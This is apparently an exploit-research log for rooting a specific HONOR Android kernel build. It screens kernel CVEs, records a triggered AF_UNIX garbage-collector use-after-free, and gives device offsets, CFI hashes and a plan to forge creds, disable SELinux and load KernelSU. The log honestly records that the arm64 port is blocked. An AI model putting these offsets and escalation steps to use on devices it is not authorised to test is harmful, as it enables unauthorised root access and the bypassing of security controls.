- **CVE-2026-43499 已被厂商回移，放弃**；这避免把时间花在已修复的
  futex 路径上。
- CVE-2026-98432 是远程 TCP UAF，评分高但手机入站面有限；若做远程
  研究再考虑。CVE-2026-99231 需先确认 app 域 io_uring seccomp。
  CVE-2026-99492 只是 Wacom 低危 companion。
- 按“单 CVE 单仓库”原则，98260 不应并入 `wacom-99490`/`wacom-99491`；
  若启动，另建独立私有仓库，先做净室移植与静态验证，不直接运行
  第三方 EXP。

### 38.3 来源

- CVE-2026-98260：VulDB <https://vuldb.com/vuln/414225>；
  YuKongA <https://github.com/YuKongA/CVE-2026-98260>；
  HONOR 6.12.38 端口 <https://github.com/woshigenm/CVE-2026-98260>；
  InfinityCore 端口
  <https://github.com/ylh440104/InfinityCore-Android-CVE-2026-98260>；
  GhostKey <https://github.com/SecPhases/CVE-2026-98260-GhostKey>。
- CVE-2026-43499：CVE 公告
  <https://lore.kernel.org/linux-cve-announce/2026052158-CVE-2026-43499-1294@gregkh/>；
  PoC <https://github.com/MobiusM/CVE-2026-43499>；
  popsicle 端口
  <https://github.com/x-spy/CVE-2026-43499-popsicle>。
- CVE-2026-98432：PoC/工具
  <https://github.com/tc4dy/CVE-2026-98432-PoC-Exploit>、
  <https://github.com/googlesky/CVE-2026-98432>。
- CVE-2026-99231：<https://feedly.com/cve/CVE-2026-99231>。
- CVE-2026-99492：<https://www.cvedetails.com/cve/CVE-2026-99492/>。
- Wacom 系列修复：Lee Jones v10 系列
  <https://lkml.org/lkml/2026/9/9/1169>；
  CVE-2026-99490 <https://vuldb.com/zh/cve/CVE-2026-99490>；
  CVE-2026-99491 <https://vuldb.com/zh/cve/CVE-2026-99491>。

## 39. 98260/64560 已适配后的新候选（2026-11-24）

第 38 节把 98260 列为头号目标；用户确认 **98260 与 64560 均已适配**，
本节据此更新并剔除。

### 39.1 已排除

- CVE-2026-98260、CVE-2026-64560：已适配，排除；
- CVE-2026-43499：本机 6.12.58 的 `remove_waiter` 已使用
  `waiter->task`（`[x22,#80]`）、锁 `task->pi_lock`、清
  `task->pi_blocked_on`，厂商已回移，排除；
- Infinity Core 其余：CVE-2026-98256（6.15+，Android GKI 5.10–6.12
  不受影响）、CVE-2026-80775（6.17+）、CVE-2026-89754（6.12 不受
  影响）、CVE-2026-98385 / 97941（7.2+）——均排除；
- CVE-2026-99506（`HUGETLBFS` 未开）、CVE-2026-99312（x86 KVM）、
  CVE-2026-99696（`OCFS2` 未开）、CVE-2026-99594（`KEXEC` 未开）、
  CVE-2026-58824（设备用 Gunyah，非 pKVM）——不适用。

### 39.2 新候选与本机判定

| CVE | 类型/评分 | 修复 | 本机 6.12.58 判定 | 可达性 |
|---|---|---|---|---|
| **CVE-2026-80521** | AF_UNIX GC UAF，本地 LPE，7.8 | 6.12.111（`1293fd69a50d…`，一行：`unix_del_edge()` 释放前 unlink `scc_entry`） | **很可能未修复**：6.12.58 < 6.12.111；构建 2026-10-22；需本地内联代码确认 | **高**：只需 `CONFIG_UNIX=y` + `SCM_RIGHTS`；无需 userns/io_uring/BPF/userfaultfd；公开 kernelCTF 6.12.95 利用，19/20 冷启动，约 11s，无 ROP/独立 KASLR |
| CVE-2026-99567 | keyring assoc_array shortcut chain，公开 root | 6.12.118（`48691075b0ad`） | 6.12.58 受影响 | **被配置挡住**：公开利用用 AF_ALG 作堆 oracle，而本机 `CONFIG_CRYPTO_USER=n`；`CONFIG_KEYS=y` 但需替代 oracle |
| CVE-2026-99284 | `skb_zerocopy()` 页缓存破坏，7.8（ZDI-CAN-33367） | 厂商 6.12.0-211.69.1；主线上游补丁 | 6.12.58 很可能受影响 | **低**：本机 `CONFIG_USER_NS=n`，公开 PoC 的 userns/IPsec 路径不可达 |
| CVE-2026-98432 | IPv4 TCP UAF，远程，9.8 | 6.12.113（`e3f33b0a1d89`） | 6.12.58 < 6.12.113，很可能未修复 | 远程；手机入站 TCP 面有限；公开 PoC 多 |
| CVE-2026-99231 | io_uring waitid UAF | 6.12.115 | 6.12.58 在范围内；`CONFIG_IO_URING=y`、`io_uring_disabled=0` | app 域 seccomp 待确认；暂无成熟 Android 利用 |
| CVE-2026-99226 / 64015 / 99223 | keyring UAF / RCU / KASLR 泄漏 | 6.12.115 / 6.12.94+ / 6.12.115 | 6.12.58 在范围内 | 无公开 LPE；优先级低于 99567 |
| CVE-2026-99492 | Wacom SW_MUTE 时序，4.7 | 6.12.117 | 6.12.58 在范围内 | 需 `/dev/uhid`；低危 Wacom companion |

### 39.3 本机配置核对

- `CONFIG_UNIX=y`、`CONFIG_KEYS=y`、`CONFIG_IO_URING=y`、
  `io_uring_disabled=0`、`CONFIG_POSIX_TIMERS=y`、`CONFIG_FUTEX_PI=y`；
- `CONFIG_CRYPTO_USER=n`（AF_ALG 不可用）→ 99567 的公开 oracle 不可用；
- `CONFIG_USER_NS=n` → 99284 的 userns/IPsec 路径不可达；
- `CONFIG_HUGETLBFS`/`OCFS2`/`KEXEC` 未开；SELinux 当前 Enforcing。

### 39.4 建议

- **头号新目标：CVE-2026-80521**。下一步先确认本机
  `unix_del_edge()` 内联代码确实缺少 `scc_entry` unlink（对比修复
  提交 `1293fd69a50d…`），再把 Google kernelCTF 的 6.12.95 利用移植
  到 g142 6.12.58；这是纯 AF_UNIX 路径，app/shell 可达性最好。
- CVE-2026-99567 作为第二候选：需要一个非 AF_ALG 的堆 oracle；否则
  公开利用无法直接落地。
- CVE-2026-98432 仅在做远程面研究时考虑；CVE-2026-99231 需先验证
  app 域 io_uring seccomp；CVE-2026-99492 只是 Wacom 低危。
- 按“单 CVE 单仓库”原则，80521 应另建独立私有仓库，不并入
  `wacom-99490`/`wacom-99491`；先净室移植与静态验证，不直接运行
  第三方 EXP。

### 39.5 来源

- CVE-2026-80521：CVE 公告
  <https://lore.kernel.org/linux-cve-announce/2026082601-CVE-2026-80521-2b35@gregkh/>；
  kernelCTF 利用
  <https://github.com/google/security-research/tree/master/pocs/linux/kernelctf/CVE-2026-80521_lts>；
  DBAPPSecurity 分析
  <https://starmap.dbappsecurity.com.cn/info/17070>；
  容器逃逸 PoC <https://github.com/Markakd/Container_escape>。
- CVE-2026-99567：OpenCVE
  <https://app.opencve.io/cve/CVE-2026-99567>；
  Ostorlab 分析
  <https://blog.ostorlab.co/linux-kernel-keyring-local-root.html>。
- CVE-2026-99284：PatchCVE
  <https://www.patchcve.com/reference/cve/CVE-2026-99284>；
  AlmaLinux
  <https://almalinux.org/et/blog/2026-10-23-zdi-can-33367/>。
- CVE-2026-98432：
  <https://github.com/tc4dy/CVE-2026-98432-PoC-Exploit>。
- CVE-2026-99231：<https://feedly.com/cve/CVE-2026-99231>。
- CVE-2026-99492：<https://www.cvedetails.com/cve/CVE-2026-99492/>。

## 40. CVE-2026-80521 实测：`__unix_gc` UAF 已触发（2026-11-24）

### 40.1 时间线与状态

- 2026-11-24 01:23:18 内核 panic；history：
  `20261124012354-57242072 reason [page_request] category [PANIC]`；
- 设备重启；当前 boot root 可用，SELinux Enforcing，
  `panic_on_oops=1`；
- panic 证据已保存：
  `<workspace>/cve-2026-80521/panic-80521.txt`
  （对应 dumplog `last_kmsg` 第 8015–8110 行）。

### 40.2 panic 栈

```
Workqueue: events_unbound __unix_gc
Unable to handle kernel paging request at virtual address dead000000000122
pc : list_move_tail+0x10/0x94
lr : __unix_gc+0x108/0x628
x8 : dead000000000122
Call trace:
 list_move_tail+0x10/0x94
 __unix_gc+0x108/0x628
Kernel panic - not syncing: Oops: Fatal exception
```

### 40.3 判定

- 这是 **CVE-2026-80521** 的 stale `scc_entry` ring：`__unix_gc` 在
  `list_move_tail` 上操作已释放/poisoned 的 `unix_vertex`；
  `dead000000000122` 是 SLUB poison 指针；
- 本机 6.12.58 缺少 6.12.111 `1293fd69a50d…` 的
  `list_del(&vertex->scc_entry)`，与静态分析一致；
- 本次确认的是 AF_UNIX/SCM_RIGHTS trigger 路径；完整 kernelCTF
  `exploit` 是 x86-64 静态二进制，不能直接在 arm64 运行；
- 这次重启不是 99490 的 wacom 路径，也不是此前的 fsnotify vendor
  panic；panic PC/lr/调用栈精确落在 80521。

### 40.4 下一步：arm64 移植

完整利用链需要在 arm64 上重做以下部分：

- KASLR/内核 text 基址：可复用现有 98499 读原语，或移植
  kernelCTF 的 prefetch 侧信道；
- direct-map 基址与内存压力布局；
- g142 6.12.58 的 `unix_stream_proto`、`unix_dgram_proto`、AF_UNIX GC
  list heads、`unix_sock.addr`(0x308 需 BTF 复核)、`xfrm_state.data`、
  `crypto_tfm`、`esp6_destroy`、`call_usermodehelper_exec_work` 等
  符号/偏移；
- Android 最终 payload（`/system/bin/sh`、SELinux、KernelSU 加载）
  替换 kernelCTF 的 `/bin/sh -c ... /flag`。

先做净室移植与静态验证，不直接运行未适配的第三方 EXP。

## 41. 80521 arm64 移植映射：g142 符号/结构与阻塞点（2026-11-24）

### 41.1 符号（link 基址 `0xffffffc080000000`）

| 符号 | 相对 base |
|---|---:|
| `unix_dgram_proto` | `0x26e3400` |
| `unix_stream_proto` | `0x26e35c8` |
| `unix_vertex_max_scc_index` | `0x26e3868` |
| `unix_unvisited_vertices` | `0x26e3870` |
| `unix_visited_vertices` | `0x26e3880` |
| `unix_vertex_grouped_index` | `0x26e3890` |
| `call_usermodehelper_exec_work` | `0x47ab1c` |
| `esp6_destroy` | `0x11e15d8` |
| `unix_close` | `0x11910bc` |
| `sock_def_wakeup` | `0x370560` |
| `unix_write_space` | `0x218dc8` |
| `sock_def_error_report` | `0xfe4ab8` |
| `unix_sock_destructor` | `0x337e04` |
| `__unix_gc` | `0x1193ec8` |

AF_UNIX 静态页（g142）：页基址 `0xffffffc0826e3000`（相对 base
`0x26e3000`），页内：dgram 0x400、stream 0x5c8、max_scc 0x868、
unvisited 0x870、visited 0x880、grouped 0x890。与 x86 kernelCTF
（stream 0x580、dgram 0x760、列表 0x9a0–0x9d0）完全不同。

### 41.2 结构（g142 BTF）

- `proto` 0x1c8：close 0、inuse_idx 0xd8、slab 0x148、obj_size
  0x150、owner 0x188 —— 与 x86 一致；
- `crypto_alg` 0x180：cra_type 0x138；`crypto_tfm` 0x20：
  refcnt 0、exit 0x10、__crt_alg 0x18；`subprocess_info` 0x60：
  work 0、path 0x28、argv 0x30、envp 0x38；
- `unix_vertex` 0x48：entry 0x10、scc_entry 0x20、out_degree 0x30；
- `unix_edge` 0x30；`scm_fp_list` 0x810：vertices 0x8、edges 0x18、
  count_unix 0x2；253 × 0x30 = 12144；
- `unix_sock` 0x480：`sk` 0x0（`struct sock` **0x348**）、addr
  **0x348**、path 0x350、iolock 0x360、bindlock 0x390、peer 0x3c0、
  vertex 0x3d0；
- `xfrm_state` 0x318：data **0x308**、dir 0x310。

### 41.3 关键阻塞

1. **`unix_sock.addr` 不再是 0x308**：Android vendor 在 `struct sock`
   尾部加了 KABI reserved/OEM 字段，`sk` 从 0x308 变为 0x348，
   `addr` 随之后移；而 `xfrm_state.data` 仍是 0x308。x86 利用的
   `0x308 == 0x308` 重叠在 g142 上失效，`esp6_destroy` 会读到
   `__kabi_reserved2` 而不是 `addr` 指针。需要替代 close 回调/字段，
   或把最终端换成不依赖该重叠的数据型链。
2. **KCFI（已确认）**：g142 的间接调用点带 hash 校验：
   `sock_close`/`__sock_release` 的 `ops->release` 期望
   `0x9f41df80`；`sk_common_release` 的 `sk_prot->destroy/unhash`
   期望 `0x27e5b9cd`；`crypto_destroy_tfm` 的 `tfm->exit` 期望
   `0x7f600466`；失败均走 `brk`。因此 x86 的 `esp6_destroy`
   （不是 `close` 原型）与 `call_usermodehelper_exec_work`
   （不是 `crypto_tfm.exit` 原型）会在 CFI 检查处失败；最终端必须
   CFI-safe 或换成 hash 匹配的函数。
3. **KASLR/direct-map**：x86 `rdtsc`/prefetch 侧信道不能直接用；
   text base 可复用 98499 读原语；direct-map 需要 arm64 `prfm` +
   `cntvct_el0` 侧信道或由 98499 的 `U` 推导。

### 41.4 下一步

- 找 `addr`/`path`（0x348/0x350）对应的替代 close 回调，但目标必须
  满足 `close` 原型的 CFI hash；
- 优先把 80521 的“静态页释放 + 回收”做成 CFI-safe 中间原语：
  - **页表回收**：静态页释放后回收为页表，GC/proto 的后续 list/字段
    写落到 PTE，形成 CFI-free 映射原语；
  - **fake `proto.slab`/`obj_size`**：触发 `kmem_cache_free` 的
    freelist 写；
  - **`proto.owner`/`module_put`** 的引用计数写；
  - 或与现有 99491 的固定 8 字节写/cred/SELinux 链组合；
- 用 98499 读原语取 text slide；direct-map 侧信道按 arm64 重写；
- 把 trigger 净室移植为 Rust（C trigger 的
  `pthread_setaffinity_np` 改为 `syscall(SYS_sched_setaffinity, ...)`
  先修编译）；
- 详细映射见
  `<workspace>/cve-2026-80521/ARM64-PORT.md`。

## 42. 80521 CFI-safe 收尾：复用 98260/99491 g142 资料（2026-11-24）

### 42.1 98260 g142 收尾事实

`g142-ref.cnTLfW/adaptation/aph136g142` 与 `g142-ref.cnTLfW/docs/`
给出的纯数据型收尾：

| 项 | 值 |
|---|---|
| `task_struct.real_cred` / `cred` | 0x8f8 / 0x900 |
| `sizeof(struct cred)` | 0xb8 |
| `cred.uid` | 0x8 |
| `cred.cap_effective` / `cap_bset` / `cap_ambient` | 0x40 / 0x48 / 0x50 |
| `cred.security` / `user_ns` | 0x80 / 0x90 |
| `CAP_FULL` | `0x1ffffffffff` |
| `init_user_ns` | `0xffffffc082572138` |
| `root_user` | `0xffffffc0825723b0` |
| `init_groups` | `0xffffffc082573878` |
| `init_ucounts` | `0xffffffc082573d48` |
| `selinux_state` | `0xffffffc0827e7a60` |

fake cred：usage 0x100000，caps 0x30–0x50 写 FULLCAP，
security 指向同页 fake blob，user/user_ns/ucounts/groups 指向
init/root 对象。98260 的 `node[0]=task+cred_slot-8`、
`node[1]=cred_kva` 先产生 uid/gid 侧写，再用额外 UAF 零写修补。

### 42.2 99491 g142 参考

当前 `wacom-99491-clean/profiles/g142ddad31e60.json`：

- `selinux_state = 0xffffffc0827e7a60`（与 98260 一致），
  `enforcing_off 0`、`initialized_off 1`、`spray_len 1664`；
- Yunnijian 收尾：最小 cred patch（`cred+0x20` 清 fsuid/fsgid，
  `cred+0x42` 得 `CapEff=0x0e00050000`）、SELinux 窗口
  （`selinux_state+0` 清零，`+1` 恢复 initialized）、KernelSU
  （`android16-6.12_kernelsu.ko`、allow_shell=1、管理器/ksud、
  音频规则，最后恢复 Enforcing）；
- `spray_len 1664` 属于 99491 的 `input_dev` kmalloc-2k spray，
  与 80521 的 pipe/AIO 页回收不同，但可作为堆 groom 参考。

### 42.3 组合设计

1. 80521 页释放 + 回收得到 **已知 KVA** 的静态页
   （`kbase + 0x26e3000`），pipe/AIO/stream 写入可控 payload；
2. 同页放 fake cred（98260 布局）或使用 99491 的最小 patch；
3. 用 `unix_unvisited_vertices`/`visited` 的 list_del/list_move
   写 `task->cred`/`real_cred` 与 `selinux_state-7`，侧效应用
   多次 GC/UAF 修正；
4. 复用 99491 的 SELinux 窗口与 KernelSU 装载，最终不经过函数
   指针，CFI-safe。

两条收尾可共用：98260 fake cred 不依赖 wacom UAF；99491 最小
patch 需要 wacom 写原语；SELinux/KSU 部分一致。下一步先验证
GC list 操作的目标可控性，再接入 98260/99491 的 reclaim/cred/KSU
收尾。

## 43. 独立 CVE-2026-80521 Rust 工程（2026-11-24）

### 43.1 工程

路径：`<workspace>/cve-2026-80521/rust/`

- `src/target.rs`：g142 6.12.58 的符号、AF_UNIX 静态页偏移、
  `proto`/`crypto`/`unix_vertex`/`unix_edge`/`cred`/SELinux 事实、
  KCFI hash、98499 KASLR 锚点；
- `src/trigger.rs`：独立 Rust 的 AF_UNIX/SCM_RIGHTS stale-SCC 触发
  （253 fd、blocked sender、GC 线程、SO_SNDBUF 唤醒、`wchan` 检测）；
- `src/main.rs`：`facts` / `preflight` / `trigger [n]`；trigger 需要
  `CVE80521_RUN=1`，`--attempt` 子进程同样受闸门保护；
- 代码：纯 Rust、无外部 crate；许可 MIT；未复制 Google/第三方代码。

### 43.2 验证

- `cargo test`：3/3 通过（符号同页、页内偏移、cred 偏移一致性）；
- `cargo build --release` 成功；
- 设备上 `preflight`（app 域）：
  - `kernel: 6.12.58-android16-6-g142ddad31e60-abogki576095858-4k`，
    与 target 完全匹配；
  - `AF_UNIX socketpair: OK`；
  - `Uid: 10299`、`CapEff: 0`、`Seccomp: 2`；
- trigger 本轮**未运行**；C 版 trigger 已确认 UAF（第 40 节 panic）。

### 43.3 尚未完成

完整独立 LPE 仍缺：

1. 80521 静态页释放后的 pipe/AIO/stream 回收与 fake cred 放置；
2. `unix_unvisited_vertices`/`visited` 的 list 操作写
   `task->cred`/`real_cred` 与 `selinux_state-7`，以及侧效应修正；
3. 98260/99491 的 SELinux 窗口与 KernelSU 收尾接入；
4. 98499 KASLR 读原语接入；
5. Google x86 stage 1–3 的可移植部分（`pause`/xdk/KASLR/CFI/偏移）
   需要 Rust 重写，不能直接使用 x86 二进制。

下一步从页释放/回收与 GC list 写目标验证开始；在此之前不重复运行
触发。

## 44. 80521 原型实测与 arm64 架构阻断（2026-11-24）

详细工程记录见 `cve-2026-80521/ARM64-PORT.md` 第 6 节。本节只列
结论与证据。

### 44.1 实测进展

- Android/arm64 移植修正：`splice` 与 stage1 sender 的 wchan 是
  `sock_wait_for_wmem`；跨进程 wchan 恒 0，改用 task stat 的 D
  状态 + sender socket `SIOCOUTQ`（`sk_wmem_alloc` > 0）判定
  “已过 `unix_prepare_fpl()`、卡在缺页”；
- 官方 mprotect stall 在本机存在 GC kworker 饿死：9000×1MiB
  mprotect 单趟 47–75ms，但 unbound GC kworker 可被同 CPU 的
  mprotect 压到 upf 后 367ms 才运行，而 fault 窗口只有约 50ms，
  fast GC 落在 sender 恢复之后；
- 改用 userfaultfd（root 可用）后 sender 在缺页上睡死，fast GC
  在 253 个顶点分配之后、sender 恢复之前完成；stage2 喷雾完成；
- 用 `unix_prepare_fpl+0x6c` / `unix_add_edges+0x258` /
  `unix_destroy_fpl+0x84` 三处 kprobe 记录未哈希顶点地址：
  stage1 GC 在 3615.335 释放 `0xffffff8b3d7ae000/60`；
  stage2 的 253 个顶点在 3615.3466–.3469 分配于
  `0xffffff8814ee5xxx` / `0xffffff8837f0cxxx`，未复用 A 槽。

### 44.2 三个阻断

1. **同 cache 回收未命中**：A 的 slab 页与 stage2 在 CPU1 的当前
   slab 不同，253 次分配全部落空，fast GC 没有消费 stage2 顶点，
   空列表/假顶点路径不触发（无 order-0 WARN）。
2. **arm64 kfree 不能释放镜像 .data 页**：假顶点路径要
   `kfree(&unix_unvisited_vertices - 0x10)`（镜像 VA）。g142 的
   `kfree` 用线性映射公式：`pfn=(obj-PAGE_OFFSET)>>12`，
   `folio=0xfffffffe_c0000000+pfn*64`；对镜像地址得到
   `pfn=0x64d7ee3`，`folio=0x00000000_535fb8c0`（64 位回绕），
   随后 `ldr [folio+8]` 在 PAN/KASAN 下缺页 oops，而不是释放页。
   x86 的 `__pa` 对 `__START_KERNEL_map` 有专门处理，官方链因此
   可行；arm64 的 `__pa` 只支持线性映射。
3. **DEBUG_LIST 阻断 unlink 写**：g142 的 `__list_del_entry`
   （`0xffffffc08004b580`）先校验 `next->prev == entry` 与
   `prev->next == entry`，失败进
   `__list_del_entry_valid_or_report`（`0xffffffc0800bb874`）并
   `brk`。经典 unlink 任意写需要知道 fake vertex 的 `entry` 地址
   并预置两个邻居的回指，当前都不具备；官方 fake-vertex 路径的
   list 操作本身合法，最后仍会走到镜像地址 kfree。`skb_queue_splice`
   虽不过 DEBUG_LIST，但写入值是 GC 本地 hitlist 指针，不可控。

### 44.3 结论

- 80521 的 stale-SCC UAF 在 g142 真实可达（第 40 节 panic），
  stage1 与 stage2 可复现；但官方“页释放 → 静态 proto 修复”收尾
  是 x86-only，g142 上命中即 panic。
- UFFD 在 app/shell 域不可用（`vm.unprivileged_userfaultfd=0`，
  uid 2000 无 CAP_SYS_PTRACE）；无特权版本仍需解决 mprotect stall
  下 GC kworker 的调度时序，或换不依赖 stall 的阻塞方式。
- 替代的 unlink 写原语也被 DEBUG_LIST 阻断；`skb_queue_splice`
  写入值不可控。目前没有找到 80521 在 g142 上的可用提权原语。
- 当前独立 LPE **未完成**；不再声称 80521 页释放链在 g142 可用。

## 45. CVE-2026-64563 实测：shell 入口不产生 stale p（2026-11-24）

### 45.1 漏洞与修复

`rhashtable_walk_start_check()` 在 `iter->walker.tbl == NULL` 的重启分支
重置 slot/skip，但（未修复版本）不清 `iter->p`；下一次
`rhashtable_walk_next()` 会用 stale `iter->p` 解引用已释放内存。修复
`ba510b5e9fe3` 只加 `iter->p = NULL;`。本机缺这一行（§4.2 已反汇编确认）。

### 45.2 入口可达性（三域实测）

| socket | app | shell | root |
|---|---|---|---|
| NETLINK_ROUTE | ok | ok | ok |
| NETLINK_SOCK_DIAG | EACCES | EACCES | ok |
| NETLINK_USERSOCK / KOBJECT_UEVENT | EACCES | EACCES | ok |
| AF_TIPC (`SOCK_RDM`/`SOCK_STREAM`) | EACCES | EACCES | ok |

真正跨 fragment 保留 `iter->p` 的是 netlink_diag（`walk_enter` 只在
`s_num==0`）与 TIPC；两者对 App/shell 都被 SELinux 拒绝
（netlink_diag 模块也未出现在模块目录/`/proc/modules`）。`/proc/net/netlink`
的 `netlink_walk_start()` 每次都调用 `rhashtable_walk_enter()`，把
`iter->p` 置 NULL 并把 `walker.tbl` 设为当前表，因此构造不出 stale p。

### 45.3 实测

在 `rhashtable_walk_start_check+0xec`（`!walker.tbl` 重启分支）和函数
入口挂 kprobe。shell 进程（comm `nlproc64563`，uid 2000）以 64 字节
buffer 反复分段读 `/proc/net/netlink`，同时绑定/关闭 NETLINK_ROUTE
socket（唯一 portid）触发 rhashtable resize。8 秒结果：

- 入口 `rhashtable_walk_start_check`：**643,242 次**，`iter->p`
  **全部 0x0**；
- 重启分支：**148 次**（均来自 nlproc64563），分支处 `walker.tbl=0`
  证明确实进入了该路径，但 `iter->p` **也全部 0x0**；
- 没有任何 `p != 0` 事件，没有 UAF 解引用。

### 45.4 结论

- CVE-2026-64563 在本机是真实未修复的 UAF 读，但 shell/App 可达的
  `/proc/net/netlink` 路径不会留下 stale p；会留下的 netlink_diag /
  TIPC 入口被 SELinux 拒绝。因此它**不是 App/shell → root 的候选**。
- §4.2/§6.3 之前“shell 可通过 /proc/net/netlink 触发同一个
  rhashtable walk”的判断修正为：确实调用同一函数，但 `walk_enter`
  重置 p，构不成该 UAF。
- 本轮没有做 root 阳性对照（按用户要求）；代码路径与 kprobe 阴性结果
  已足以判定 shell 不可达。
- 剩余未测方向：CVE-2026-98788（futex private hash）、
  CVE-2026-98507（rmap barrier）；12 月公告 / 新 kernelCTF；厂商驱动
  自定义接口审计。

## 46. CVE-2026-98788 / 98507 版本核对（2026-11-24）

### 46.1 CVE-2026-98788：6.17+，本机不适用

- CVE affected 版本：**6.17 起**（`lessThan 6.17` unaffected），修复在
  7.2.10 / 7.3；
- 引入提交 `56180dd20c19`（"futex: Use RCU-based per-CPU reference
  counting instead of rcuref_t"），6.12.58 没有这套 per-mm
  `futex_private_hash` / `phash.batches` 代码；
- v6.12.58 的 `kernel/futex/core.c`、`pi.c` 中无 `pivot_hash`、
  `futex_ref_drop`、`batches`；g142 vmlinux 只有旧的 `futex_hash`，
  无 `futex_pivot_hash`/`futex_ref_drop` 符号。

结论：不适用，移出候选。§25.6 的该方向是 NVD 批次里的推测项，未做
版本核对。

### 46.2 CVE-2026-98507：适用、修复缺失，但利用未证明

- CVE affected 版本：2.6.36 起；**6.12.112 起（含）才不受影响**，
  本机 6.12.58 在受影响区间；
- 修复 `badedec499f63`（上游 `b6ac0b3f6013`，2026-09-29）在
  `__anon_vma_prepare()` 把
  `vma->anon_vma = anon_vma;` 改为
  `smp_store_release(&vma->anon_vma, anon_vma);`，arm64 应编译为
  `stlr`；
- g142 的 `__anon_vma_prepare`（`0xffffffc0800d20e4`）在对应位置仍是
  `str x21, [x20, #0x40]`，函数内没有 `stlr`/`dmb` 配对——**修复
  未回移，本机受影响**；
- 入口：匿名页缺页/mmap/fork 的 `anon_vma_prepare`，App/shell 可达；
  这与报告中的 arm64 生产 hung task 一致（缺失 barrier 导致
  `reusable_anon_vma()` 看到未初始化的 anon_vma，SLAB_TYPESAFE_BY_RCU
  复用后可能锁错 root）。

目前状态：**live bug，但没有公开利用，也没有已证明的写原语**。已知
影响是 hung task/anon_vma root UAF；竞态窗口是 barrier 缺失这种极窄
的弱内存序窗口，用户态可控性未验证。若要继续，需要先设计无破坏的
观测（kprobe `reusable_anon_vma` / `smp_store_release` 配对、mmap
merge 与缺页风暴），再评估是否值得做触发。

## 47. 厂商接口面与 Rust ashmem（2026-11-24）

### 47.1 非 root 可达面（定向 open 实测）

| 设备 | App | Shell |
|---|---|---|
| `/dev/ashmem` | OK | EACCES |
| `/dev/file_deleted` | OK | OK |
| `/dev/kgsl-3d0` | OK | OK |
| `/dev/binder` | OK | OK |
| `/dev/uhid` | EACCES | OK |
| chrMiscDevice/fmps/dsm/dubai/cvp/fastrpc/spcom/… | EACCES | EACCES |

所有 HONOR/Qualcomm 厂商专有节点对 App/shell 均被 SELinux 拒绝；新的
可审计面只剩 ashmem、file_deleted、kgsl、binder、uhid。

### 47.2 `/dev/ashmem` 是 HONOR 自研 Rust 驱动

符号表确认驱动由 Rust 实现（`ashmem_rust` crate，非上游 C ashmem）：

- `Ashmem` 实现 `MiscDevice`：`open`/`release`/`ioctl`/`compat_ioctl`/
  `mmap`/`llseek`/`read_iter`/`show_fdinfo`；
- `ashmem_range`：`Area::pin/unpin`、`AshmemGuard::{insert_lru,
  shrink_range, free_lru}`、`range_has_unpinned_page`、`ASHMEM_MUTEX`、
  `ASHMEM_SHRINKER`、`LRU_COUNT`；
- `shmem`：`ashmem_vmfile_mmap`、`ashmem_vmfile_get_unmapped_area`、
  `SHMEM_FOPS_ONCE`；
- 自定义 `ashmem_toggle` 三个 misc 节点：
  `ashmem_ignore_unset_prot_read`、`ashmem_ignore_unset_prot_exec`、
  `ashmem_unpinning_enable`（`/proc/misc` 260/261/262）。

App 域实测（fd 打开成功）：

- `ASHMEM_SET_NAME`/`GET_NAME` 正常；
- `SET_SIZE(16384)`/`GET_SIZE` 返回 16384（这两个 ioctl 传值，不是
  指针）；
- `SET_PROT_MASK(3)`/`GET_PROT_MASK` 返回 3；
- `mmap(PROT_READ|WRITE, MAP_SHARED)` 成功，可写；
- `ASHMEM_PIN`/`ASHMEM_UNPIN` 均返回 0；
- `ASHMEM_GET_PIN_STATUS` 带指针返回 EFAULT（行为与上游不同，待查）；
- 三个 toggle 节点 App 可打开、可读：`ignore_unset_prot_read=0`、
  `ignore_unset_prot_exec=0`、`unpinning_enable=1`；节点 0666，App
  可写（会改变全局 ashmem 行为）。

### 47.3 审计起点（尚无结论）

`Area::pin`/`unpin` 反汇编可见 range 起止比较、list 指针更新、
refcount（`ldaddl`/`refcount_warn_saturate`）、`fput`、`krealloc`
和 `ASHMEM_MUTEX` 加锁；这是 ashmem range/LRU/文件引用逻辑的核心。
下一步：

1. 映射 `Area`/`AshmemRange`/`AshmemGuard` 的字段与引用计数不变量，
   审计 pin/unpin 与 shrinker 的交互（double-free/UAF/链表损坏）；
2. 审计 `SET_SIZE` 与 mmap/PIN 的边界（offset+len 溢出、跨 size、
   非页对齐、重复 pin/unpin）；
3. 审计 `ashmem_vmfile_mmap`/`get_unmapped_area` 与 shmem fops 的
   VMA 生命周期；
4. 在 App 域做边界值探针（不改全局 toggle），确认是否有可观测的
   异常/崩溃。

目前**没有**确认的漏洞或写原语；这是新的、App 可达的自研 Rust
驱动攻击面。

## 48. 12 月公告 / 新 kernelCTF 分析（2026-11-24）

### 48.1 12 月公告

- 官方 AOSP ASB 索引最新仍是 2026-11（SPL 2026-11-01/05）；
  第三方已出现 2026-12-01 SPL 的解读文章，但没有内核 CVE 列表。
- 预计 12 月初正式发布；届时再按“逐条修复提交 + g142 反汇编核验”
  的方法筛选，不能用 SPL 推断。

### 48.2 新 kernelCTF

- 官方 6.12 LTS 最新仍是 `EK-56661_lts`、`CVE-2026-80521_lts`
  （80521 已在本报告 §44 关闭），之后**没有新的 6.12 LTS 提交**。
- 2026-11 的新提交是 COS / kvmCTF / v8CTF。COS 的 12 条 CVE：
  23074(teql)、23111/23231/23272/23278/23392/31418
  (nf_tables/ipset)、23274(xt_IDLETIMER)、31419(bonding)、
  43501(ipv6 RPL)；23209/23273 只影响 ≤6.1。
- 其中覆盖 6.12.58 的 10 条全部需要 **CAP_NET_ADMIN** 或特权网络
  配置（创建 qdisc/bonding、nft/ipset/iptables、RPL），本机
  `CONFIG_USER_NS=n`、App/shell 无 CAP_NET_ADMIN → **不可达**。
- 第三方 `J-jaeyoung/security-research` 的 CVE-2026-46242
  lts-6.12.67 分支：该 bug 的修复已在厂商 6.12.58 上回移
  （§17 的 eventpoll 核验），不可用。

### 48.3 结论

- 本轮没有新的 App/shell 可达内核提权候选；12 月公告需等发布后
  再筛，新 kernelCTF 则继续关注 6.12 LTS 目录。
- 现有可继续的方向仍是 ashmem 源码级审计（§47）与厂商接口。

## 49. 11 月与近一周细查（2026-11-24）

数据：NVD `keywordSearch="Linux kernel"`，`published 2026-11-17..24`：
**493 条**，其中 **455 条**未被本报告前文点名。逐条看标题与子系统，
再按“App/shell 可达 + 内存破坏”过滤。

### 49.1 过滤出的新项与判定

| CVE | 子系统 | 判定 |
|---|---|---|
| 99800 | io_uring task context | App ENOSYS / shell EPERM，seccomp 阻断 |
| 99617 | arm64 `/dev/mem` mmap 溢出 | 需 /dev/mem，root-only；且是 DoS |
| 99661 | mm/gup GUP-fast 溢出 | §24 已核：无 app syscall 入口 |
